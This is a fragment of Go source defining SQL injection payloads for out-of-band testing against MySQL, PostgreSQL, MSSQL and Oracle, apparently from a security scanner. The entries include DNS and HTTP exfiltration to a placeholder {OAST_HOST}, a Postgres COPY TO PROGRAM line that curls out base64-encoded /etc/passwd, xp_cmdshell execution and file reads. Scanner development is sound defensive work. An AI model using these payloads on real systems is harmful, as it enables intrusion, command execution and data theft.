	{Value: "' AND LOAD_FILE(CONCAT('\\\\\\\\',(SELECT @@version),'.{OAST_HOST}\\\\test.txt'))--", Technique: TechBlind, DBType: MySQL, Description: "MySQL LOAD_FILE UNC DNS exfil"},

	// PostgreSQL — COPY ... PROGRAM or COPY ... FROM (RCE on superuser)
	{Value: "'; COPY (SELECT version()) TO PROGRAM 'curl http://{OAST_HOST}/?v=$(cat /etc/passwd|base64)'--", Technique: TechStacked, DBType: PostgreSQL, Description: "Postgres COPY TO PROGRAM exfil (requires superuser)"},
	{Value: "'; SELECT pg_read_file('/etc/passwd')--", Technique: TechStacked, DBType: PostgreSQL, Description: "Postgres pg_read_file (file read)"},

	// MSSQL — xp_dirtree (UNC path triggers SMB → DNS resolves OAST)
	{Value: "'; EXEC master..xp_dirtree '\\\\{OAST_HOST}\\share'--", Technique: TechStacked, DBType: MSSQL, Description: "MSSQL xp_dirtree DNS exfil"},
	{Value: "'; EXEC master..xp_cmdshell 'nslookup {OAST_HOST}'--", Technique: TechStacked, DBType: MSSQL, Description: "MSSQL xp_cmdshell nslookup (requires sysadmin)"},
	{Value: "'; DECLARE @v VARCHAR(8000); SELECT @v=(SELECT @@version); EXEC('master..xp_dirtree ''\\\\'+@v+'.{OAST_HOST}\\\\test'';')--", Technique: TechStacked, DBType: MSSQL, Description: "MSSQL OAST with embedded version"},

	// Oracle — UTL_HTTP / UTL_INADDR / DBMS_LDAP for DNS exfil
	{Value: "'||(SELECT UTL_HTTP.REQUEST('http://{OAST_HOST}/?v='||(SELECT user FROM dual)) FROM dual)||'", Technique: TechBlind, DBType: Oracle, Description: "Oracle UTL_HTTP exfil"},
	{Value: "'||(SELECT UTL_INADDR.GET_HOST_ADDRESS((SELECT user FROM dual)||'.{OAST_HOST}') FROM dual)||'", Technique: TechBlind, DBType: Oracle, Description: "Oracle UTL_INADDR DNS exfil"},
	{Value: "'||(SELECT DBMS_LDAP.INIT((SELECT user FROM dual)||'.{OAST_HOST}',80) FROM dual)||'", Technique: TechBlind, DBType: Oracle, Description: "Oracle DBMS_LDAP DNS exfil"},
}
